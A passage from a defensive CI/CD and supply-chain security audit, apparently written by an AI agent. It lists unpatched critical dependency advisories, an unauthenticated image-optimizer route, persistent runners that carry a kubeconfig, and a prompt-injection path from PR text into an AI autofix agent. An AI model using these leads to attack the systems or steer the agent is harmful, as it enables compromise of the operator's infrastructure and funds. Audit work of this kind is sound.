 Release profile: Cargo.toml:304 `[profile.release] lto="thin"` only: overflow-checks OFF (default) and panic=unwind, on a money-handling codebase (CLAUDE.md contract uses checked arithmetic by convention; no compiler enforcement). rust-toolchain.toml pins channel 1.97.1 (good). No deny.toml; `cargo-audit` job in ci.yml:1107 runs only on `schedule`/`workflow_dispatch` but the workflow has NO schedule trigger (comment 1108: "Only manual dispatch reaches this job today"), so advisories are not gated; `cargo install cargo-audit --locked` is unpinned. Dependabot cargo weekly -> dev (good).
- Remediation: enable scheduled cargo-audit/deny + required on promotion PRs; `cargo update -p rustls -p rustls-webpki -p h2 -p tokio -p anyhow -p zstd`; bump jsonwebtoken to 10.x; set `overflow-checks = true` for release in money crates; replace bincode 1.x.
- Regression: `cargo audit` clean or allowlisted with justification.
- References: RUSTSEC; CWE-1104; OWASP A06.

### SCM-009  ops (public control plane): Next.js 16.2.9 / next-auth 5.0.0-beta.31 / sharp 0.34.5 with critical advisories; no dependabot
- Class: PLAUSIBLE-NEEDS-VALIDATION
- Severity: High   Confidence: Medium
- Affected: ops package.json:48-49 (`"next":"16.2.9"`, `"next-auth":"5.0.0-beta.31"`), pnpm-lock (sharp 0.34.5), src/middleware.ts
- Evidence: `pnpm audit --prod --json` in ops snapshot: 8 critical, 25 high, 20 moderate, 1 low (399 deps). Critical: next GHSA-2464-fhr4-w9xw (RCE in Image Optimization API with SVG; fixed >=16.4.1, sharp >=0.35.5), GHSA-2xp9-vwfh-vxw4 (AVIF), GHSA-673q-mjm6-r5xr (RCE in `use cache` returning typed arrays), GHSA-vcvr-r3jv-pc5j (next/og ImageResponse), GHSA-p293-qw3h-jr36 (Windows only, n/a); high next GHSA-6gpp-xcg3-4w24 (middleware bypass; applies only with Turbopack + single-locale i18n: ops next.config.ts has no i18n, so NOT affected), SSRF in rewrites/image optimizer, DoS in Server Actions; next-auth critical GHSA-8fpg-xm3f-6cx3 (config error -> auth checks fail open), GHSA-7rqj-j65f-68wh (email normalizer: affects Email provider, ops uses Google only), high GHSA-xmf8-cvqr-rfgj, moderate OAuth state/PKCE cookie binding. The ops middleware matcher excludes `_next/image` (src/middleware.ts config) so the image optimizer is unauthenticated. Reachability: SVG/AVIF RCE needs an attacker-controlled image to be fed to `/_next/image`; next.config.ts has no `images.remotePatterns` (remote sources refused by default), `next/og`/"use cache" not used (grep: only components/brand.tsx next/image), so exploitation looks unlikely but is not proven impossible (`public/` SVGs, uploads via /api/modal/upload go to blob storage).
 No `.github/dependabot.yml` in ops; Dependabot security updates disabled on the repo (IAM-002 evidence). `pnpm-workspace.yaml` allowBuilds restricts lifecycle scripts (good: prisma/esbuild only).
- Missing property: patch currency on an internet-reachable service whose compromise = SCM-001 impact.
- Attack scenario: unauthenticated request to `/_next/image` or an auth-fail-open config error.
- Validation needed: confirm image optimizer disabled or sharp version at runtime (`pnpm why sharp` in the image), and whether ops host is internet-reachable without Cloudflare Access (lead says ops hosts are behind CF flexible SSL; out of my domain).
- Remediation: upgrade next >=16.4.1 (sharp >=0.35.5), next-auth to stable 5.x, set `images.unoptimized:true` if not needed, add dependabot.
- Regression: pnpm audit --prod shows 0 critical.
- References: CWE-1104, CWE-94.
- Related: SCM-001, SCM-007

### SCM-010  Python services: st-support (internet-open LB) and st-ai carry known-vulnerable libs
- Class: DEFENSE-IN-DEPTH
- Severity: Medium   Confidence: Medium
- Affected: st crates/st-support/uv.lock, crates/st-ai/uv.lock
- Evidence: Dependabot (GET) open alerts: critical certifi GHSA-6q48-6c7w-9gw2 (compromised emSign roots; fix 2026.10.18; locked 2026.7.22, both services), PyJWT critical GHSA-ffc3-869f-jxw9 + 6 high in st-support (locked 2.13.0, fix 2.14.0; PyJWT is only an indirect dep of `mcp`, no `jwt.` call in st-support code), st-ai already on pyjwt 2.14.0 (and uses HS256 decode at st_ai/api/auth.py:109, not the vulnerable asymmetric/JWK paths); urllib3 2.7.0 two high (fix 2.8.0) both; pydantic-ai 2.28.0 high GHSA-6fqq-452j-qhrp (concurrency slot leak -> DoS, fix 2.53.0); black high (dev). st-support-public (9.141.151.255) is open to 0.0.0.0/0 (lead fact). Defender also lists "Update pyjwt" (9 resources), "Update pydantic-ai" (8).
- Remediation: `uv lock --upgrade-package` the above; dependabot uv is already weekly but PRs target dev and are not merged quickly (alerts dated 09-30). Regression: dependabot alerts closed.
- References: CWE-1104.

### SCM-011  fe (browser) dependency advisories
- Class: DEFENSE-IN-DEPTH
- Severity: Low   Confidence: Medium
- Affected: fe pnpm-lock.yaml
- Evidence: `pnpm audit --prod`: 2 critical, 21 high, 19 moderate, 5 low (1190 deps). Critical: dompurify 3.4.4-3.4.16 GHSA-cg2g-xh64-v4q7 (via posthog-js; SAFE_FOR_TEMPLATES bypass; PostHog uses it for surveys) fix >=3.4.17; shell-quote GHSA-pqg4-j6r4-53mv (dev/walletconnect node-side; package.json overrides pin ^1.9.0 which is still <1.11). High: react-router >=7.12.0<7.18.2 (RSC-mode CSRF; app is SPA, n/a), bigint-buffer (via @solana/spl-token), axios/follow-redirects/undici/hono/browserslist/source-map-js (Node-side paths under Privy/WalletConnect/vite; not reachable in browser bundle), zod. Overrides present: axios ^1.18.1 (still <1.20.0). `prepare` script only sets hooksPath (benign). No `.npmrc`. Dependabot weekly to dev (good) but 1 approver (SCM-003).
- Remediation: bump posthog-js/dompurify, react-router, vite, shell-quote override; fix overrides. Regression: audit shows 0 critical.

### SCM-012  Defender for Containers posture
- Class: DEFENSE-IN-DEPTH
- Severity: Low   Confidence: Medium
- Evidence: ops MCP `defender_security` (read): secure score 5/25 (20%); 774 findings (204 High); top recommendations: pcre2 (14 resources), zlib (10), pyjwt (9), "Upgrade Kubernetes nodes" (9), glibc (8), pydantic-ai (8), krb5, otel sdk, x/crypto; Containers plan Standard only on franktrench-production, `staging` cluster plan Free/unmonitored; 0 runtime alerts in 30 days. No evidence in repo of a review cadence or ticket linking Defender findings (k8s/frankfurt/docs/DEFENDER.md describes setup). Base images are unpinned (SCM-007) so findings recur on rebuild.
- Remediation: weekly triage, rebuild on base-image CVE, node image upgrades, enable plan on `staging` cluster. 

### SCM-013  ops and fe/st gate coverage gaps (CodeQL, secret scanning)
- Class: DEFENSE-IN-DEPTH
- Severity: Low   Confidence: Medium
- Evidence: `code_security: disabled` on all three repos (no GHAS), no CodeQL workflow in any `.github/workflows`; st memory notes a CodeQL autofix experiment but nothing runs. Blocking gates: st = flow-guard + gate-check; fe = none enforced; ops = none. Greptile-gate (fe/st) runs on `pull_request_target` but does not check out PR code (greptile-gate.yml:42-49 uses base ref, `persist-credentials:false`, permissions read-only/checks:write) - safe pattern; it is not a required check on st main ruleset.
- Remediation: enable CodeQL default setup + require it; make greptile-gate required on main.

### SCM-014  idl-canary / persistent self-hosted runners and missing secrets
- Class: CONFIRMED-MISCONFIG
- Severity: Low   Confidence: Medium
- Affected: st idl-canary.yml:107-160; persistent runners `trenchers-ops-1` (label trenchers-arm64-ops), `trenchers-deploy-1` (trenchers-arm64-deploy)
- Evidence: `live` job (non-PR, any branch via workflow_dispatch) runs on `trenchers-arm64-ops` and references secrets SOLANA_RPC_URL, SLACK_ALERTS_WEBHOOK_URL, AZURE_PAGER_TENANT_ID/CLIENT_ID/CLIENT_SECRET (lines 113-160), none of which exist in the repo secret list or env secrets (org secrets list empty) -> the venue-IDL canary pages nowhere (silent). architect/ci-deploy-environments.md "Not done": the ops VM "still accepts jobs from any branch (runner-group restriction pending)": runner group 4 `Default` (selected repos) has `restricted_to_workflows:false`. ghcr-retention.yml runs on the same VM with repo-level KUBECONFIG_TESTING + `packages: write`. PR/CI jobs use the ARC pool `trenchers-arm64-k8s` (no secrets; one pod per job, fresh FS; privileged dind) and `trenchers-arm64-light` pods; GitHub-hosted fork PRs are not possible (private, no forks). Blacksmith runner groups are `allows_public_repositories:true` and offline.
- Impact: any branch can run code on a persistent VM that also carries the testing kubeconfig; alerting gap for IDL drift.
- Remediation: restrict runner group to main/workflows, ephemeral runners; create the missing secrets or retire the job.

### SCM-015  ghcr-retention can delete images still running in prod
- Class: CONFIRMED-MISCONFIG
- Severity: Low   Confidence: Medium
- Evidence: ghcr-retention.yml:48-80 collects in-use tags from the TESTING cluster only (and refuses if it is prod), then `scripts/ghcr-prune.sh` keeps newest KEEP=40 versions + PROTECTED_TAGS + those tags; `gh api -X DELETE .../versions/<id>` (script lines 84-93) with GITHUB_TOKEN `packages: write`. Prod running tags are not protected unless they fall in the newest 40. A rollback target older than 40 builds, or a pod restart after prune, would hit ImagePullBackOff (availability).
- Remediation: also protect tags read from prod (read-only get) and rollback SHAs; dry-run default.

### SCM-016  claude-review-autofix (fe): AI agent commits to PR branches - well constrained
- Class: DEFENSE-IN-DEPTH (design reviewed; negative result with residuals)
- Severity: Informational   Confidence: High
- Affected: fe `.github/workflows/claude-review-autofix.yml`
- Evidence: triggers only on Greptile/Copilot bot reviews (exact `[bot]` logins and type Bot; lines 55-69), base=dev only, same-repo only, non-draft, branch-name regex `^[A-Za-z0-9._/-]+$` (line ~100), 3-round cap, actions SHA-pinned, GITHUB_TOKEN read-only in the autofix job, commit through Claude GitHub App token, `--allowedTools` allowlist (no arbitrary Bash; only git/gh read, pnpm tsc/eslint/vitest), disallowed edits to .github/.claude/.git, PROTECTED_RE blocks package.json, pnpm-lock, .env*, vercel.json, CODEOWNERS (line 268), pre-push guard (no history rewrite, own branch only, pnpm build must pass), `--ignore-scripts` install. Pushes land on a PR into dev; merge still needs the code-owner human (SCM-003) and dev -> main promotion.
 Residuals: (1) prompt injection path PR text/code -> Greptile/Copilot review text -> Claude prompt; contained by the allowlist and protected paths, but source edits to ordinary code are allowed; (2) `vitest` executes PR code in a job that has CLAUDE_CODE_OAUTH_TOKEN/LINEAR_API_KEY in env (writers can read those repo secrets anyway: IAM-001); (3) no required status checks on dev/main means a bad autofix commit is gated by human review only. st has no equivalent autofix workflow.
- Remediation: keep; add required CI; move CLAUDE token/LINEAR key to an environment.

### SCM-017  Unpinned/unchecksummed tool downloads in deploy jobs
- Class: DEFENSE-IN-DEPTH
- Severity: Low   Confidence: High
- Evidence: deploy-frankfurt.yml:~620 `curl -fsSL -o /usr/local/bin/sops https://github.com/getsops/sops/releases/download/v3.9.1/...` (version pinned, no checksum/signature) in the job that holds the cluster-admin kubeconfig and Azure SOPS creds; ci.yml:1124 `cargo install cargo-audit --locked` unpinned; Dockerfile cargo-chef unpinned.
- Remediation: verify sha256 (checksums file) or use a pinned setup action; pin versions.

---
## Verified-secure / rejected hypotheses
- REJECTED: prod auto-deploy on merge. deploy-frankfurt.yml is `workflow_dispatch` only; `production` environment restricted to `main` (branch_policy `main` via API); deploy jobs read the kubeconfig from the environment.
- REJECTED: staging deploy = prod admin. Staging env holds SA `staging/gh-deploy-staging` bound by RoleBinding `gh-deploy-staging-edit` -> `edit` in ns staging (live) plus a name-scoped Role in `monitoring`; ValidatingAdmissionPolicy staging-pod-guard (per doc) blocks privileged/hostPath/nodeName. Residual: staging shares the prod cluster, no NetworkPolicy (lead fact).
- REJECTED: pull_request_target code execution. Only greptile-gate uses it (st+fe) and it checks out the base branch with persist-credentials:false and read-only token; no PR-head checkout.
- REJECTED: secrets via `${{ }}` in `run:`/logs: all `github.event.*`/`inputs.*` text goes through `env:` except SCM-004; kubeconfig written to $RUNNER_TEMP with umask 077; sops output shredded; default workflow permissions = read, can_approve_pull_request_reviews=false (st, fe, ops).
- REJECTED: fork PR secret exposure (repos private, allow_forking=false).
- REJECTED: workflow-level over-broad permissions: st/fe workflows declare `permissions: contents: read` or `{}`; write only in build/push jobs and main-flow-guard sync job (contents:write on light-pool pod, SHA-pinned).
- REJECTED: image build secrets: no ARG/ENV secrets, .dockerignore excludes .env*.
- REJECTED: committed Solana keypair arrays / provider tokens / credentialed URLs in the three snapshots (grep results empty apart from tests and dev compose).
- SOPS: `.sops.yaml` uses Azure Key Vault keys only (`age: []` in every file; no age private key on disk found), sops-prod/sops-stag; access governed by Key Vault RBAC with audit logs. Encrypted regex limited to data/stringData. k8s secrets enc files contain only ENC[...] values (checked names only).
- PyJWT in st-ai is 2.14.0 (fixed). jsonwebtoken/CVE-2026-25537 not exploitable without a signing key.
- Default SA in trenchers has no RoleBindings (live RBAC scan), so SA-token automount is low-risk in that namespace.
- Cluster-admin gh-deploy-prod confirmed (`kubectl get clusterrolebinding gh-deploy-prod`); only SAs bound in ns ci-deployers: default, gh-deploy-prod.

## Coverage
Inspected: all 24 st workflows, 5 fe, 3 ops (triggers, permissions, uses pins, secret refs, injection sinks); st Dockerfiles (3 + st-ai, st-support), ops Dockerfiles; .sops.yaml, k8s/frankfurt/secrets key names, ci-deployer.yaml (both clusters), docs SECRETS.md, architect/ci-deploy-environments.md and ci-runners-arc.md; Cargo.lock/OSV; pnpm audit fe+ops; dependabot configs; git history (.env.frankfurt, .envrc.local, dump.rdb, fe env files); GitHub org/repo/ruleset/environment/secret-name/runner APIs (GET); local credential file metadata; live k8s RBAC and workload securityContext/envFrom (kubectl get); Defender via ops MCP.
Not inspected / limited: GHCR package visibility (403, needs read:packages); org 2FA per-member list; contents of any secret or old kubeconfig validity; `cargo tree` feature reachability (not run); Cloudflare worker secrets (infra/cloudflare-worker has no secrets in wrangler.toml; not deeper); st-support/st-ai Python code beyond JWT use; osv.dev second-source scan of pnpm-lock (pnpm audit used; OSV only for Rust); scripts/dev-pull-env.sh read: it decrypts k8s/<env>/secrets.enc.yaml with sops (Azure KV Crypto User or SP vars) into a gitignored 0600 `.env.*.local` without printing: acceptable (note: path k8s/<env>/secrets.enc.yaml is stale vs k8s/frankfurt/secrets/ - tooling bug).
Commands: gh api GETs (orgs, repos, rulesets, environments, secrets names, runners, dependabot alerts), kubectl get (clusterrolebinding, rolebindings, deploy/sts), az account show / role assignment list / ad sp show / ad app credential list (read), git log/show/cat-file, python3 -I scripts (OSV), curl api.osv.dev (public), pnpm audit, ops MCP secrets_scopes + defender_security. The `trenchers-ops-ro` MCP failed to connect (401 revoked/expired token). One denied action: reading live trenchers-secrets to hash-compare (IAM-003).
Requests to production/public endpoints: none.

## Open questions needing access or authorized tests
1. Is the old repo-level admin kubeconfig (KUBECONFIG_FRANKFURT 2026-06-16) still valid? (owner: `auth can-i` with it, check cert expiry/AKS credential rotation.)
2. Hash-compare leaked `.env.frankfurt` values (commit 56ba75b9d) against live trenchers-secrets by key name (owner-run, print SAME/DIFFERENT only); likewise HELIUS/JUPITER keys in `.envrc.local` history.
3. GHCR package visibility (`gh auth refresh -s read:packages`) and whether org members have 2FA (`filter=2fa_disabled`).
4. Is ops `/_next/image` reachable unauthenticated from the internet and is sharp 0.34.5 present in the running image?
5. Do `AZURE_CLIENT_*` secrets in ops repo equal trenchers-cli or a different SP (scope)?
6. Whether quinn-proto/zstd are actually compiled into any shipped binary (`cargo tree -i`).
